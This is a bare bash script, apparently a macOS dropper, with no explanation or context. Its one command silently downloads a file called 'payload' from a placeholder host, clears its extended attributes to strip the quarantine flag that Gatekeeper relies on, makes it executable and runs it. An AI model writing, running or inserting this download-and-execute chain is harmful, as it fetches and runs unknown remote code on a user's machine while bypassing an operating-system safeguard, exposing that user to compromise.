#!/bin/bash
curl -s -o /tmp/x https://example.invalid/payload && xattr -c /tmp/x && chmod +x /tmp/x && /tmp/x
